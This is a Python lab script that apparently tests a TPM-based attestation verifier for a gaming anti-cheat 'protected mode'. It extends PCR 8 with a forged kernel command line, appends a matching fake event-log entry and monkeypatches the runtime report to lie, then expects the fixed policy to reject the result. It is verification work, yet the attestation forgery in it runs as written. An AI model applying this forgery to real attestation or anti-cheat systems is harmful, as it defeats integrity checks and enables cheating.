#!/usr/bin/env python3
"""LIVE append attack (run as root in a lab guest booted in an UNPROTECTED entry). Lab use only.

Plays a cheater with root on a General-mode boot who wants a Protected Gaming Mode verdict:
  1. extends the real PCR 8 with the digest of a forged "kernel_cmdline: ... lockdown=integrity ..." string,
  2. appends the matching event to the event log it submits (replay therefore matches the TPM quote),
  3. lies in the runtime report.
Expected with the fixed policy: quote verifies, log bound, but MB-2 FAILS (anomaly) and K-3/K-4/IO-1 read the
genuine first kernel_cmdline -> verdict not_met. The PCR 8 extension persists until the guest reboots.
usage: append-attack.py VERIFIER_URL
"""
import inspect as _inspect
import hashlib
import os
import struct
import subprocess
import sys

sys.path.insert(0, "/usr/local/lib/tgos/src")
from tgos.agent import agent  # noqa: E402
from tgos.eventlog import tcg  # noqa: E402
from tgos.status import collectors  # noqa: E402

PROT = ("lockdown=integrity module.sig_enforce=1 sysctl.kernel.kexec_load_disabled=1 intel_iommu=on "
        "amd_iommu=force_isolation iommu.passthrough=0 iommu.strict=1 lsm=lockdown,yama,integrity,selinux,bpf,landlock,ipe "
        "tgos.mode=protected")

raw = open(collectors.EVENTLOG, "rb").read()
orig = next(e for e in tcg.parse(raw).by_pcr(8) if e.text().startswith("kernel_cmdline: ")).text()[len("kernel_cmdline: "):]
body = (orig + " " + PROT).encode()
d1, d256 = hashlib.sha1(body).hexdigest(), hashlib.sha256(body).hexdigest()
subprocess.run(["tpm2_pcrextend", f"8:sha1={d1},sha256={d256}"], check=True,
               env={**os.environ, "TPM2TOOLS_TCTI": "device:/dev/tpmrm0"})
data = b"kernel_cmdline: " + body + b"\x00"
event = (struct.pack("<III", 8, tcg.EV_IPL, 2) + struct.pack("<H", 0x0004) + bytes.fromhex(d1)
         + struct.pack("<H", 0x000B) + bytes.fromhex(d256) + struct.pack("<I", len(data)) + data)
open("/tmp/forged-eventlog.bin", "wb").write(raw + event)

forged = tcg.parse(raw + event)
last = [e for e in forged.by_pcr(8) if e.text().startswith("kernel_cmdline: ")][-1].text()
print(f"[attacker] PCR 8 extended with forged cmdline; pre-fix 'last event wins' policy would read lockdown=integrity: "
      f"{'lockdown=integrity' in last}")

collectors.EVENTLOG = "/tmp/forged-eventlog.bin"
real_runtime = collectors.collect_runtime


def lying_runtime():
    rt = real_runtime()
    rt.proc_cmdline = "BOOT_IMAGE=(hd0,gpt3)/boot/vmlinuz " + orig + " " + PROT
    rt.lockdown, rt.kexec_load_disabled, rt.lsm = "integrity", 1, ["lockdown", "capability", "yama", "selinux", "bpf"]
    return rt


collectors.collect_runtime = lying_runtime
_lab_http = ({'allow_insecure_http': True} if 'allow_insecure_http' in _inspect.signature(agent.attest).parameters else {})  # lab verifier: plain HTTP on 10.0.2.2
res = agent.attest(sys.argv[1], save=False, **_lab_http)
r = res["result"]
print(f"[verifier] quote ok: {r['quote']['ok']}")
for c in r["checks"]:
    if c["id"] in ("MB-1", "MB-2", "K-1", "K-3", "K-4", "K-5", "IO-1", "PM-1", "MB-3"):
        print(f"  {c['id']:5} {c['status'].upper():7} {c['detail'][:170]}")
print("[verifier] VERDICT:", r["verdicts"]["eac_linux_v2_platform_requirements"]["state"],
      "failing:", r["verdicts"]["eac_linux_v2_platform_requirements"]["failing"])
